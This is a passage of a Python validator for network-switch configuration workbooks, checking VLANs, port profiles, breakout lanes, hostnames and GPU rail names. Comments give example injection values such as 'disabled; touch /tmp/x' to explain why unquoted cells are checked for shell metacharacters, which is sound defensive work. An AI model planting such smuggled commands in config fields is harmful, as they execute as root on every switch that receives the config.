            # Inter-VRF relay is the documented design intent (ERA Network
            # Architecture Principals deck): clients in INBAND obtain leases
            # from a server reachable via OOB or EXIT. The daemon for `target`
            # routes to the client subnet via the cores' VRF route-leak
            # (`route-import from-vrf list <client_vrf>` is emitted by the
            # core template for OOB and EXIT). No client-vs-target VRF
            # mismatch check here.

    # R3-22: warn on DHCP Relay table rows that have zero client VLANs.
    # Operator configured a server-group but no VLAN opts into it — the
    # relay daemon won't get any downstream traffic. Likely the operator
    # forgot the per-VLAN `DHCP Relay Client` column.
    vrfs_with_clients = set()
    for v in parsed_vlans:
        client = v.get('dhcp_relay_client', '').strip()
        if not client or client.lower() == 'no':
            continue
        for target in [c.strip().upper() for c in client.split(',') if c.strip()]:
            vrfs_with_clients.add(target)
    for vrf in relay_vrfs:
        if vrf not in vrfs_with_clients:
            result.warn("VLANs & Profiles",
                        f"DHCP Relay table has a row for VRF '{vrf}' but no "
                        f"VLAN row has DHCP Relay Client set to '{vrf}'. The "
                        f"server-group will be emitted with no downstream "
                        f"interfaces — relay daemon will get no traffic. "
                        f"Set DHCP Relay Client on at least one VLAN row, "
                        f"or remove the unused DHCP Relay table entry.")


# Regexes used by Network Profile validation. Profiles matching these
# names are auto-resolved by the parser (regardless of whether they
# appear in Port Profiles), so they shouldn't be flagged.
_GPU_RAIL_PLANE_PROFILE_RE = re.compile(
    r'^gpu[\s_-]*rail[\s_-]*\d+([\s_-]*plane[\s_-]*\d+)?$', re.IGNORECASE)
_GPU_PLANE_PROFILE_RE = re.compile(
    r'^gpu[\s_-]*plane[\s_-]*\d+$', re.IGNORECASE)
# Air-prefix must have non-empty content after the dash. `'Air -'` alone
# is accepted by the old regex but the parser silently drops the row
# (no specific Air-injection logic to handle it).
_AIR_PREFIX_RE = re.compile(r'^air\s*-\s*\S', re.IGNORECASE)

# Per-rail GPU Wire Map profiles, e.g. "GPU Rail 3 Plane 1" / "GPU Rail 3".
# These resolve to a VLAN row, and excel_parser renders their ports with the GPU
# port profile, so anything that needs their electrical shape has to use that.
# Separators match excel_parser's rail regexes and the profile-name check.
_GPU_RAIL_PROFILE_RE = re.compile(
    r'^gpu[\s_-]*rail[\s_-]*\d+(?:[\s_-]*plane[\s_-]*\d+)?$', re.IGNORECASE)
_GPU_PROFILE_NAME = 'GPU Network'


def _effective_port_profile(prof, declared):
    """The Port Profiles row whose Breakout/Lanes/Speed a Wire Map
    Network Profile is rendered with.

    excel_parser renders per-rail GPU ports ("GPU Rail 1", "GPU Rail 1
    Plane 1") with the GPU Network profile's geometry and ignores a Port
    Profiles row of the rail's own name, so a rail resolves to
    _GPU_PROFILE_NAME whenever that is declared (and, when it is not, only if
    the rail has no row of its own). Without this the largest port population
    in the fabric goes unchecked, silently. Anything else is unchanged.
    """
    if isinstance(prof, str) and _GPU_RAIL_PROFILE_RE.match(prof) \
            and (_GPU_PROFILE_NAME in declared or prof not in declared):
        return _GPU_PROFILE_NAME
    return prof


# Known disable markers that the topology generator + parser actually
# recognize. Substring matching on 'disabled' is too loose — it accepts
# `'Air - Disabled Test'` and `'disabled-port'` which the parser would
# either silently drop or emit as a live cable, contradicting operator
# intent. Use exact-match (case-insensitive) against this allow-list.
_DISABLE_MARKER_VALUES = {
    'disabled',
    'unused',
    'port disabled by neighbor',
}


_VALID_PORT_MODES = {'access', 'trunk', 'hybrid', 'l2', 'l3'}

# (breakout, lanes) pairs the core/csl/cl config template can actually render.
#
# roles/core/templates/core_nvue_cli.j2 buckets ports into exactly three
# groups -- 4x/2-lane, 2x/4-lane, 8x/1-lane -- with NO else branch. A port
# carrying any other pair is silently dropped from the breakout section, but
# its sub-ports (swpNs0, swpNs1, ...) are still emitted into `type swp`, the
# bonds and the BGP neighbors, because those lists come from the Wire Map
# independently. The result is a config referencing sub-ports that were never
# created -- it generates and validates fine, then fails at `nv config apply`
# on the switch.
#
# This was unreachable while breakout/lanes were hardcoded constants in
# excel_parser. Making the Port Profiles sheet authoritative turned it into a
# live operator-reachable path, so it needs a gate here.
#
# All three pairs multiply to 8, which is the lane budget of one SN5600/SN5610
# cage. breakout == 1 means "use the whole port" and needs no breakout line, so
# it is not gated here; validate_whole_port_profile_modes limits it to the
# supported whole-port profiles.
_RENDERABLE_BREAKOUT_LANES = {(2, 4), (4, 2), (8, 1)}

# Supported whole-port (Breakout 1) profiles, as (lanes, speed), per serving
# model. A whole port gets no breakout or lanes-per-port line, so it runs on all
# of its lanes; Speed is emitted as `link speed` on swpN (ADR-0133). Tested
# against data-models/models/switches/*.yaml; kept here because data-models
# does not ship in the public tree. WHOLE_PORT_SUPPORTED_LINE is the error text
# and must list exactly these.
WHOLE_PORT_SUPPORTED_LINE = ("* Supported whole-port profiles: fabric ports - "
                             "400G or 800G with 8 lanes; SN2201 uplinks - 100G "
                             "with 4 lanes.")
# The GPU profile is never whole-port in the current design: every architecture's
# GPU NIC is broken out (data-models/models/*.yaml, GPU Network nic_models).
# Worded as a design fact, not a hardware limit.
GPU_WHOLE_PORT_UNSUPPORTED_LINE = (
    "* A whole-port (Breakout 1) GPU Network profile is not supported by the "
    "current ERA design. Use the Breakout, Lanes and Speed of the "
    "architecture's GPU NIC (for example 400G, Breakout 2, Lanes 4).")
_WHOLE_PORT_MODES = {
    'SN5600': frozenset({(8, '800G'), (8, '400G')}),  # front panel swp1-64
    'SN2201': frozenset({(4, '100G')}),  # QSFP28 uplinks swp49-52, 1x100G
}


# Port Profiles columns whose value is rendered UNQUOTED into a root-executed
# switch config. SHELL_INJECTION_PRONE_KEYS guards the Settings sheet only, so
# these need their own check: a `Speed` or `Auto-Negotiate` cell reading
# `disabled; touch /tmp/x` renders as
# `nv set interface ... link auto-negotiate disabled; touch /tmp/x`
# and runs as root on every switch carrying that profile. The parser also
# whitelists both values, so this is defence in depth — but the operator should
# be told at validate time rather than silently losing their input.
# Every Excel-authored cell whose value is rendered UNQUOTED into a
# root-executed switch config. SHELL_INJECTION_PRONE_KEYS guards the Settings
# sheet only; these are the other operator-supplied surfaces that reach a
# template verbatim.
#
# Verified vectors before this check existed: a VRF Name of
# `OOB; touch /tmp/x` reached vrf_vnis and rendered as `nv set vrf OOB; touch
# /tmp/x ...`, and a Port Profiles Auto-Negotiate cell of `disabled; touch
# /tmp/x` rendered as `nv set interface ... link auto-negotiate disabled;
# touch /tmp/x`. Both execute as root on every switch that gets the config.
#
# Entries are (sheet, section-header-in-column-1 or None, {column: label}).
# A section entry scans from its header row until column 1 goes blank; a None
# section scans the whole sheet from row 2.
_UNQUOTED_EXCEL_CELLS = (
    ("VLANs & Profiles", "VRF Name", {1: "VRF Name"}),
    ("VLANs & Profiles", "VLAN ID", {2: "VLAN Name"}),
    ("VLANs & Profiles", "Profile", {6: "VRF", 8: "Speed", 11: "Auto-Negotiate"}),
    ("Prefix lists", None, {1: "List name", 3: "Match", 4: "Max prefix length",
                            5: "Action"}),
    ("Route policy", None, {1: "Route-map", 2: "Rule", 3: "Action",
                            4: "Match type", 5: "Match value", 6: "Set type",
                            7: "Set value"}),
    ("Community lists", None, {1: "Community-list", 2: "Rule", 3: "Action",
                               4: "Community"}),
    ("ACLs", None, {1: "ACL name", 3: "Protocol", 4: "Dest port", 5: "Action"}),
)


def _check_unquoted_cell(sheet, row_label, label, raw, result):
    if raw in (None, ''):
        return
    text = str(raw).strip()
    if not text:
        return
    if len(text) > _MAX_SETTINGS_SCALAR_LEN:
        result.error(sheet,
                     f"{row_label}: {len(text)}-character {label} value exceeds the "
                     f"{_MAX_SETTINGS_SCALAR_LEN}-char limit. This renders into a "
                     f"root-executed switch config.")
        return
    m = _SHELL_META_RE.search(text)
    if m:
        result.error(sheet,
                     f"{row_label}: {label} value {text!r} contains the disallowed "
                     f"character {m.group()!r}. This value is rendered unquoted into "
                     f"a root-executed config script, so shell metacharacters and "
                     f"control characters are rejected to prevent command injection.")


# Node / system names are hostnames. They are used three ways, all of which
# require this charset:
#   * rendered UNQUOTED as `nv set interface <bond> description <name>` in a
#     root-executed config — a name of `node; touch /tmp/x` executes as root;
#   * written verbatim into the generated ansible `inventory/hosts`;
#   * used as an NVUE object name, where a space silently truncates the value.
#
# Deliberately stricter than _SHELL_META_RE, which permits spaces and `/`.
# Verified against all twelve shipped workbooks: 33,201 names, zero characters
# outside this set — so the strictness costs nothing.
_HOSTNAME_RE = re.compile(r'^[A-Za-z0-9._-]+$')

# (sheet, {column-header: label}) — resolved BY HEADER NAME, never by position
# (ERA-81), and skipped silently when the sheet or column is absent.
_HOSTNAME_COLUMNS = (
    ("Nodes", {"Name": "node Name"}),
    ("Wire Map", {"System Name (A)": "System Name (A)",
                  "System Name (B)": "System Name (B)"}),
)


def validate_node_name_charset(wb, result):
    """Node and Wire Map system names must be valid hostnames."""
    seen = set()
    for sheet, columns in _HOSTNAME_COLUMNS:
        if sheet not in wb.sheetnames:
            continue
        ws = wb[sheet]
        header = [str(c.value or '').strip() for c in ws[1]]
        for col_name, label in columns.items():
            if col_name not in header:
                continue
            col = header.index(col_name) + 1
            for row in range(2, ws.max_row + 1):
                raw = ws.cell(row, col).value
                if raw in (None, ''):
                    continue
                text = str(raw).strip()
                if not text or text in seen:
                    continue
                if _HOSTNAME_RE.match(text):
                    continue
                seen.add(text)
                result.error(sheet,
                             f"{label} {text!r} is not a valid hostname — only "
                             f"letters, digits, dot, underscore and hyphen are "
                             f"allowed. This name is rendered unquoted into a "
                             f"root-executed config (`nv set interface <bond> "
                             f"description <name>`) and written into the generated "
                             f"ansible inventory, so shell metacharacters and "
                             f"spaces are rejected to prevent command injection.")


def validate_unquoted_excel_cells(wb, result):
    """Reject shell metacharacters in every Excel cell that renders unquoted.

    The Settings sheet has had this protection since the 2026-06-30 security
    review (SHELL_INJECTION_PRONE_KEYS). These are the operator-supplied cells
    on the other sheets that reach a template verbatim — VRF and VLAN names,
    the Port Profiles VRF/Speed/Auto-Negotiate columns, and the policy sheets'
    names, actions and match values.
    """
    for sheet, section, columns in _UNQUOTED_EXCEL_CELLS:
        if sheet not in wb.sheetnames:
            continue
        ws = wb[sheet]
        if section is None:
            start, stop_on_blank = 2, False
        else:
            hdr = None
            for row in range(1, min(ws.max_row, 200) + 1):
                if str(ws.cell(row, 1).value or '').strip() == section:
                    hdr = row
                    break
            if hdr is None:
                continue
            start, stop_on_blank = hdr + 1, True
        for row in range(start, ws.max_row + 1):
            first = ws.cell(row, 1).value
            if stop_on_blank and first in (None, ''):
                break
            if not stop_on_blank and all(
                    ws.cell(row, c).value in (None, '') for c in columns):
                continue
            row_label = f"row {row}" + (
                f" ({str(first).strip()})" if first not in (None, '') else "")
            for col, label in sorted(columns.items()):
                _check_unquoted_cell(sheet, row_label, label,
                                     ws.cell(row, col).value, result)


_PROFILE_VLAN_TITLES = {
    'native/access vlan': 'Native/Access VLAN',
    'allowed vlans': 'Allowed VLANs',
    'untagged vlan': 'Untagged VLAN',
}


def validate_trunk_untagged_vlan(ws, result):
    """ERA-210 / ADR-0154: a profile's untagged VLAN is one whole number.

    Native/Access VLAN and Untagged VLAN each hold one VLAN written as digits
    (an integral numeric cell is fine; the text '300.0' is not). A bridged
    profile with Allowed VLANs is a trunk and needs one of the two, or its VLAN
    list would be rendered as `access <list>`. An L3 port is unbridged and
    ignores these fields (`validate_port_profiles` warns).
    """
    in_section, col_map = False, {}
    for row in range(1, ws.max_row + 1):
        val = ws.cell(row=row, column=1).value
        if isinstance(val, str) and val.strip() == 'Port Profiles':
            in_section = True
            continue
        if not in_section:
            continue
        if not val or str(val).strip() == 'DHCP Relay':
            break
        name = str(val).strip()
        if name == 'Profile':
            col_map = {str(h).strip().lower(): c
                       for c in range(1, ws.max_column + 1)
                       if (h := ws.cell(row=row, column=c).value)}
            continue
        if not col_map:
            continue
        mode = str(ws.cell(row=row, column=col_map.get('port mode', 2)).value or '')
        if mode.strip().lower() not in _VALID_PORT_MODES - {'l3'}:
            continue  # not a profile row, or an unbridged L3 port
        present = {}
        for label in ('native/access vlan', 'untagged vlan'):
            col = col_map.get(label)
            cv = ws.cell(row=row, column=col).value if col else None
            if cv is None or (isinstance(cv, str) and not cv.strip()):
                continue
            present[label] = cv
            if not isinstance(cv, str) or cv.strip().isdigit():
                continue
            # validate_port_profiles reports a list, a non-number and an
            # out-of-range id; it accepts the rest ('300.0', '300,', '+300',
            # ','), which the parser refuses.
            tokens = [t.strip() for t in cv.split(',') if t.strip()]
            if len(tokens) > 1:
                continue
            fix = 'Enter one VLAN number as digits, e.g. 300.'
            if tokens:
                try:
                    whole = float(tokens[0])
                except ValueError:
                    continue
                if not whole.is_integer() or not 1 <= whole <= 4094:
                    continue
                fix = f"Enter {int(whole)}."
            result.error("VLANs & Profiles",
                         f"{result.at('VLANs & Profiles', row, col)}: "
                         f"{_PROFILE_VLAN_TITLES[label]} {cv!r} of profile "
                         f"'{name}' is not a whole VLAN number. {fix}")
        acol = col_map.get('allowed vlans')
        allowed = ws.cell(row=row, column=acol).value if acol else None
        if str(allowed or '').strip() and not present:
            ncol = col_map.get('native/access vlan', 3)
            result.error("VLANs & Profiles",
                         f"{result.at('VLANs & Profiles', row, ncol)}: "
                         f"profile '{name}' lists Allowed VLANs "
                         f"'{str(allowed).strip()}' but has no Native/Access "
                         f"VLAN and no Untagged VLAN. Enter the trunk's "
                         f"untagged VLAN in Native/Access VLAN, or in "
                         f"Untagged VLAN.")


def validate_port_profiles(ws, result):
    """Validate the Port Profiles section of VLANs & Profiles.

    Rules:
      - Port Mode must be one of access / trunk / hybrid / L3
        (case-insensitive). Other values silently misconfigure ports.
      - When Port Mode is L3 the port is unbridged — Allowed VLANs,
        Untagged, LACP Bypass are meaningless and indicate operator
        confusion about the profile shape. Warn so they fix one or
        the other.
      - When Port Mode is L3 a VRF column value is REQUIRED; the L3
        port has to land in *some* VRF.

    Designed for the STORAGE VRF rollout (Storage Uplink profile uses
    Port Mode = L3), but applies generally: any L3 port the operator
    declares goes through these checks.
    """
    in_section = False
    header_row = None
    col_map = {}
    for row in range(1, ws.max_row + 1):
        val = ws.cell(row=row, column=1).value
        if isinstance(val, str) and val.strip() == 'Port Profiles':
            in_section = True
            continue
        if not in_section:
            continue
        if not val:
            break  # blank row ends the section
        val_str = str(val).strip()
        if val_str == 'DHCP Relay':
            break  # next section
        if val_str == 'Profile':
            # Column-header row — capture positions of optional columns.
            header_row = row
            for c in range(1, ws.max_column + 1):
                h = ws.cell(row=row, column=c).value
                if h:
                    col_map[str(h).strip().lower()] = c
            continue
        if header_row is None:
            continue  # data row without a header — skip
        name = val_str
        mode_raw = ws.cell(row=row, column=col_map.get('port mode', 2)).value
        if mode_raw is None or str(mode_raw).strip() == '':
            continue  # blank row inside section — already handled by parser
        mode = str(mode_raw).strip().lower()
        if mode not in _VALID_PORT_MODES:
            result.error("VLANs & Profiles",
                         f"Port Profiles row {row} ('{name}'): Port Mode "
                         f"'{mode_raw}' is not recognized. Allowed: "
                         f"{', '.join(sorted(_VALID_PORT_MODES))}.")
            continue
        # The parser maps these four to NVUE `enabled`/`disabled` and drops
        # anything else, so refuse anything else here rather than lose it.
        an_col = col_map.get('auto-negotiate')
        an = ws.cell(row=row, column=an_col).value if an_col else None
        if an not in (None, '') and str(an).strip() \
                and str(an).strip().lower() not in _VALID_AUTO_NEGOTIATE:
            result.error("VLANs & Profiles",
                         f"{result.at('VLANs & Profiles', row, an_col)}: "
                         f"Auto-Negotiate {an!r} of profile '{name}' is not "
                         f"recognized. Allowed: on, off, enabled, disabled "
                         f"(on = enabled, off = disabled), or blank to leave "
                         f"the switch default.")
        # Catch the Excel-autocast-ate-the-commas footgun. Operator types
        # '400,500' into the Allowed VLANs cell; Excel decides it's a number
        # and stores it as 400500. Parser then emits `vlan 400500`, NVUE
        # rejects (out of 1-4094), era-apply.service fails at first boot.
        # Same for Native/Access and Untagged columns. Fail loud at validation
        # so this can't reach a deploy again.
        for vlan_col_label in ('native/access vlan', 'allowed vlans', 'untagged vlan'):
            vc = col_map.get(vlan_col_label)
            if not vc:
                continue
            cv = ws.cell(row=row, column=vc).value
            if cv in (None, ''):
                continue
            ref = result.at('VLANs & Profiles', row, vc)
            single = vlan_col_label != 'allowed vlans'
            title = _PROFILE_VLAN_TITLES[vlan_col_label]
            if isinstance(cv, str) and not cv.strip():
                result.error("VLANs & Profiles",
                             f"{ref}: {title} of profile "
                             f"'{name}' holds only whitespace. Clear the cell "
                             f"or enter a VLAN; `make generate` stops with a "
                             f"traceback on it.")
                continue
            # Coerce numeric cells to int up front so float autocast (e.g.
            # Excel saving as 400500.0) doesn't slip past the int(tok) parse
            # below — `int('400500.0')` would raise ValueError and the token
            # would be silently skipped, defeating the whole guard.
            if isinstance(cv, float) and cv.is_integer():
                cv = int(cv)
            tokens = [t.strip() for t in str(cv).split(',') if t.strip()]
            if single and len(tokens) > 1:
                result.error("VLANs & Profiles",
                             f"{ref}: {title} {cv!r} of "
                             f"profile '{name}' lists more than one VLAN. "
                             f"Enter exactly one; list tagged VLANs under "
                             f"Allowed VLANs.")
                continue
            for tok in tokens:
                if not single and re.fullmatch(r'\d+\s*-\s*\d+', tok):
                    continue  # NVUE range, e.g. 300-310
                try:
                    vid = int(tok)
                except ValueError:
                    # Try float-shaped strings ("400500.0") before giving up.
                    try:
                        f = float(tok)
                        vid = int(f) if f.is_integer() else None
                    except ValueError:
                        vid = None
                    if vid is None:
                        result.error("VLANs & Profiles",
                                     f"{ref}: {title} {cv!r} "
                                     f"of profile '{name}' is not a whole "
                                     f"VLAN number ('{tok}').")
                        continue
                if vid < 1 or vid > 4094:
                    hint = (' — looks like Excel auto-cast a comma-separated '
                            'list into a single number. Format the cell as Text '
                            'and re-enter (e.g. "400,500"), or prefix with an '
                            "apostrophe ('400,500).") if vid > 4094 and ',' not in str(cv) else ''
                    result.error("VLANs & Profiles",
                                 f"Port Profiles row {row} ('{name}'): "
                                 f"{vlan_col_label.title()} value {cv!r} contains "
                                 f"VLAN id {vid} outside the valid 1-4094 range."
                                 f"{hint}")
        # Breakout / Lanes must be positive integers. excel_parser does a bare
        # int() on these when building port profiles, so a non-numeric cell
        # (e.g. "4x", "two") crashes `make generate`/`make deploy` with an
        # uncaught ValueError. Catch it here with an actionable message.
        numeric = {}
        for num_label in ('breakout', 'lanes'):
            nc = col_map.get(num_label)
            if not nc:
                continue
            nv = ws.cell(row=row, column=nc).value
            if nv in (None, ''):
                continue
            ok = (isinstance(nv, (int, float)) and float(nv).is_integer() and int(nv) > 0) \
                or (isinstance(nv, str) and nv.strip().isdigit() and int(nv.strip()) > 0)
            if not ok:
                result.error("VLANs & Profiles",
                             f"Port Profiles row {row} ('{name}'): {num_label.title()} "
                             f"value {nv!r} must be a positive whole number (e.g. 4). "
                             f"A non-numeric value crashes `make generate`.")
            else:
                numeric[num_label] = int(float(nv))

        # The pair has to be one the config template can render -- see
        # _RENDERABLE_BREAKOUT_LANES. An unrenderable pair produces a config
        # that passes every check here and then fails on the switch, which is
        # the worst place to find out.
        bk, ln = numeric.get('breakout'), numeric.get('lanes')
        if bk is not None and ln is not None and bk > 1 \
                and (bk, ln) not in _RENDERABLE_BREAKOUT_LANES:
            valid = ', '.join(f"{b}x/{l}-lane" for b, l in
                              sorted(_RENDERABLE_BREAKOUT_LANES, reverse=True))
            result.error("VLANs & Profiles",
                         f"Port Profiles row {row} ('{name}'): Breakout {bk}x with "
                         f"Lanes {ln} is not a supported combination "
                         f"({bk} x {ln} = {bk * ln} lanes; one SN5600/SN5610 cage "
                         f"has 8). Supported: {valid}. The config template would "
                         f"emit no breakout line for these ports while still "
                         f"referencing their sub-ports, so the switch would "
                         f"reject the config at apply time.")

        if mode == 'l3':
            # L3 ports are unbridged. Allowed VLANs / Untagged /
            # LACP Bypass are L2 concepts.
            for incompat_label, incompat_col in (
                    ('Allowed VLANs', col_map.get('allowed vlans')),
                    ('Untagged VLAN', col_map.get('untagged vlan')),
                    ('LACP Bypass', col_map.get('lacp bypass'))):
                if not incompat_col:
                    continue
                cell_val = ws.cell(row=row, column=incompat_col).value
                # Treat explicit-off ('No', 'false', 0) the same as unset —
                # operators commonly leave the cell as 'No' meaning "feature
                # disabled" which is what L3 mode wants anyway.
                if cell_val in (None, '', 0):
                    continue
                if isinstance(cell_val, bool) and cell_val is False:
                    continue
                if isinstance(cell_val, str) and cell_val.strip().lower() in ('no', 'false', '0'):
                    continue
                result.warn("VLANs & Profiles",
                            f"Port Profiles row {row} ('{name}'): Port Mode "
                            f"= L3 but '{incompat_label}' is set ({cell_val!r}). "
                            f"L3 ports are unbridged; the value is ignored.")
            vrf_col = col_map.get('vrf')
            vrf_val = ws.cell(row=row, column=vrf_col).value if vrf_col else None
            if vrf_val is None or str(vrf_val).strip() == '':
                result.error("VLANs & Profiles",
                             f"Port Profiles row {row} ('{name}'): Port Mode "
                             f"= L3 requires a VRF assignment. L3 ports must "
                             f"live in some VRF; default VRF works for a "
                             f"local-loopback peer, otherwise pick a declared "
                             f"VRF (e.g. STORAGE for external storage uplinks).")


def _collect_port_profile_names(ws):
    """Return the set of Port Profile row names from VLANs & Profiles."""
    profiles = set()
    in_section = False
    for row in range(1, ws.max_row + 1):
        val = ws.cell(row=row, column=1).value
        if isinstance(val, str) and val.strip() == 'Port Profiles':
            in_section = True
            continue
        if not in_section:
            continue
        if not val:
            # Blank row → end of section
            break
        val_str = str(val).strip()
        if val_str in ('Profile', 'DHCP Relay'):
            # Header row or next section
            if val_str == 'DHCP Relay':
                break
            continue
        profiles.add(val_str)
    return profiles


def validate_gpu_vlan_mode_consistency(settings, parsed_vlans, result):
    """Cross-check Settings.gpu_vlan_mode against the actual VLAN rows.

    - per_rail mode: must have at least one `gpu_rail<N>` VLAN row.
    - per_rail_per_plane mode: must have at least one `gpu_rail<R>_plane<P>` row.
    - single mode: warn if any `gpu_rail*` rows are present (operator
      likely forgot to flip the mode).
    - any mode: the GPU plane/rail indices must be consistent with the origin
      the parser detects for this workbook.

    Catches the silent-failure case where an operator sets the mode but
    forgets to add the matching VLAN rows — the parser would otherwise
    fall back to no per-rail emission and the operator wouldn't know
    until they inspected the generated configs.

    Example names are ADR-0044 zero-based (`gpu_rail0`, `gpu_rail0_plane0`).
    Pre-ADR-0044 one-based workbooks are still accepted verbatim; the origin
    is detected per workbook, not enforced.
    """
    mode = str(settings.get('gpu_vlan_mode') or 'single').strip().lower()
    if mode not in ('single', 'per_rail', 'per_rail_per_plane'):
        # validate_settings already emits an error for invalid mode
        return

    # Index-origin sanity comes first: once the parser has picked an origin,
    # an out-of-range or non-contiguous index set means the workbook mixes
    # bases, and every later name-based check would be reasoning about the
    # wrong fabric. Reported rather than guessed.
    for message in gpu_index_errors(v.get('name') for v in parsed_vlans):
        result.error("VLANs & Profiles", message)

    rail_rows = []
    rail_plane_rows = []
    for v in parsed_vlans:
        name = (v.get('name') or '').strip().lower()
        if re.match(r'^gpu_rail\d+_plane\d+$', name):
            rail_plane_rows.append(name)
        elif re.match(r'^gpu_rail\d+$', name):
            rail_rows.append(name)

    if mode == 'per_rail':
        if not rail_rows:
            result.error("Settings",
                         "gpu_vlan_mode = 'per_rail' but no gpu_rail<N> "
                         "VLAN rows exist in VLANs & Profiles. "
                         "Add rows named gpu_rail0, gpu_rail1, … (one per "
                         "rail, numbered from 0) with VRF=GPU, or change "
                         "gpu_vlan_mode to 'single'. Existing one-based "
                         "gpu_rail1, gpu_rail2, … sheets are also accepted.")
        if rail_plane_rows:
            result.error("Settings",
                         f"gpu_vlan_mode = 'per_rail' but gpu_rail<R>_plane<P> "
                         f"rows are present ({len(rail_plane_rows)}). "
                         f"Switch to 'per_rail_per_plane' mode, or rename "
                         f"the rows to gpu_rail<N> (drop the _plane suffix).")
    elif mode == 'per_rail_per_plane':
        if not rail_plane_rows:
            result.error("Settings",
                         "gpu_vlan_mode = 'per_rail_per_plane' but no "
                         "gpu_rail<R>_plane<P> VLAN rows exist in "
                         "VLANs & Profiles. Add rows named "
                         "gpu_rail0_plane0, gpu_rail0_plane1, gpu_rail1_plane0, … "
                         "(one per rail × plane combination, numbered from 0) "
                         "with VRF=GPU. Logical plane 0 lands on the physical "
                         "plane 1 switches. Existing one-based "
                         "gpu_rail1_plane1, … sheets are also accepted.")
        if rail_rows:
            result.error("Settings",
                         f"gpu_vlan_mode = 'per_rail_per_plane' but plain "
                         f"gpu_rail<N> (no _plane suffix) rows are present "
                         f"({len(rail_rows)}). Either add _plane<P> to each "
                         f"row name, or switch to 'per_rail' mode.")
    elif mode == 'single':
        if rail_rows or rail_plane_rows:
            count = len(rail_rows) + len(rail_plane_rows)
            result.error("Settings",
                         f"gpu_vlan_mode = 'single' but {count} gpu_rail* "
                         f"VLAN row(s) are defined — the parser would ignore "
                         f"them. Set gpu_vlan_mode = 'per_rail' "
                         f"(or 'per_rail_per_plane') to use them, or "
                         f"delete the unused rows (ADR-0184).")


def validate_8x_breakout_odd_ports(ws, result, sheet_name="Wire Map"):
    """Enforce the 8x-breakout convention: odd base port + adjacent disabled.

    On Spectrum switches, configuring a port for 8-way breakout consumes
    the lanes of the adjacent (next-higher) cage. The conventional layout
    pairs an ODD base port (8x configured) with the EVEN port one above
    it (consumed; not independently usable).

    Detected from the Wire Map: a port is 8x-broken-out when any sub-port
    index >= 4 (`swpNs4`..`swpNs7`) appears for that base. 4x breakout
    exposes only s0..s3; 8x extends to s4..s7. Reliable signal.

    Rules:
      1. ERROR if the 8x base port is EVEN — convention violation; the
         adjacent (base+1) port would have to be odd, which breaks the
         odd-canonical-even-consumed pairing.
      2. ERROR if the adjacent port (base+1) has ANY live Display=Yes
         row pointing at a non-disabled Network Profile — that port is
         supposed to be consumed by the 8x breakout, not independently
         cabled.
    """
    # Build column lookup (header-name with positional fallback)
    headers = {}
    for c in range(1, ws.max_column + 1):
        h = ws.cell(1, c).value
        if h:
            headers[str(h).strip().lower()] = c

    display_col = headers.get('display in air', 1)
    sysname_a_col = headers.get('system name (a)',
                    headers.get('system name', 2))
    port_a_col = headers.get('port (a)', headers.get('nic/port', 3))
    sysname_b_col = headers.get('system name (b)',
                    headers.get('switch name', 5))
    port_b_col = headers.get('port (b)', headers.get('switch port', 6))
    np_col = headers.get('network profile')

    def _parse(port_str):
        """Return (base, sub) or None. sub is None when no sub-port."""
        if not port_str:
            return None
        m = re.match(r'^swp(\d+)(?:s(\d+))?$', str(port_str).strip(),
                     re.IGNORECASE)
        if not m:
            return None
        return (int(m.group(1)),
                int(m.group(2)) if m.group(2) is not None else None)

    # Pass 1: walk every row, build {(switch, base_port): max_sub_idx} map.
    # Consider BOTH sides of each row — a sub-port can appear in either
    # the A column or the B column (cluster-to-cluster ISL rows have
    # switch names on both sides).
    breakout = {}
    for r in range(2, ws.max_row + 1):
        for sw_col, port_col in [(sysname_a_col, port_a_col),
                                  (sysname_b_col, port_b_col)]:
            sw = ws.cell(r, sw_col).value
            port = ws.cell(r, port_col).value
            if not sw or not port:
                continue
            parsed = _parse(port)
            if parsed is None or parsed[1] is None:
                continue
            base, sub = parsed
            key = (str(sw).strip(), base)
            if key not in breakout or sub > breakout[key]:
                breakout[key] = sub

    # 8x-breakout candidates: any base with max sub_idx >= 4
    eight_x_ports = sorted([(sw, b) for (sw, b), s in breakout.items()
                            if s >= 4])

    # Pass 2: index all live cabling by (switch, base_port). A row counts
    # as "live" if Display=Yes AND its Network Profile is not a known
    # disabled/unused marker.
    DISABLED_PROFILE_KEYWORDS = ('disabled', 'unused', 'do not connect')
    live_rows_by_port = {}  # (switch, base) -> list of (row, port_str, profile)
    for r in range(2, ws.max_row + 1):
        display = str(ws.cell(r, display_col).value or '').strip().lower()
        if display != 'yes':
            continue
        np = ws.cell(r, np_col).value if np_col else None
        np_lower = str(np or '').lower()
        if any(kw in np_lower for kw in DISABLED_PROFILE_KEYWORDS):
            continue
        for sw_col, port_col in [(sysname_a_col, port_a_col),
                                  (sysname_b_col, port_b_col)]:
            sw = ws.cell(r, sw_col).value
            port = ws.cell(r, port_col).value
            if not sw or not port:
                continue
            parsed = _parse(port)
            if parsed is None:
                continue
            base = parsed[0]
            key = (str(sw).strip(), base)
            live_rows_by_port.setdefault(key, []).append(
                (r, str(port).strip(), np))

    # Pass 3: emit rules
    for sw, base in eight_x_ports:
        # Rule 1: base must be odd
        if base % 2 == 0:
            result.error(
                sheet_name,
                f"{sw}: swp{base} has 8x breakout (sub-port s4-s7 in use), "
                f"but base port number is EVEN. The convention is to "
                f"configure 8x on the ODD port and leave the adjacent "
                f"even port disabled. Move to swp{base - 1} or swp{base + 1} "
                f"(whichever is odd) and re-wire."
            )
            continue
        # Rule 2: adjacent base+1 must not be live-cabled
        adj_key = (sw, base + 1)
        if adj_key in live_rows_by_port:
            adj_rows = live_rows_by_port[adj_key]
            sample = ', '.join(
                f"row {r} ({p}, profile={np!r})" for r, p, np in adj_rows[:3]
            )
            if len(adj_rows) > 3:
                sample += f", ... ({len(adj_rows)} total)"
            result.error(
                sheet_name,
                f"{sw}: swp{base} has 8x breakout consuming the lanes of "
                f"swp{base + 1}, but swp{base + 1} has live Display=Yes "
                f"cabling: {sample}. The 8x breakout makes swp{base + 1} "
                f"unusable independently — remove its rows or mark them "
                f"with a 'Disabled by Neighbor' / 'Unused' Network Profile."
            )


def validate_wiremap_network_profiles(wb, result):
    """Verify every Wire Map row's Network Profile resolves to something.

    A profile is valid if it matches one of:
      - A row name in the Port Profiles section of VLANs & Profiles
      - A VLAN row name matching gpu_rail<N>[_plane<P>] (rail/plane modes)
      - A VLAN row name matching gpu_plane<N> (dual-plane mode)
      - Starts with 'Air -' (Air-injected infrastructure rows)
      - Is blank/None (skipped row)

    Anything else is an undefined profile — likely a typo or a missing
    Port Profiles entry. Severity: error (parser silently skips bad
    rows otherwise).
    """
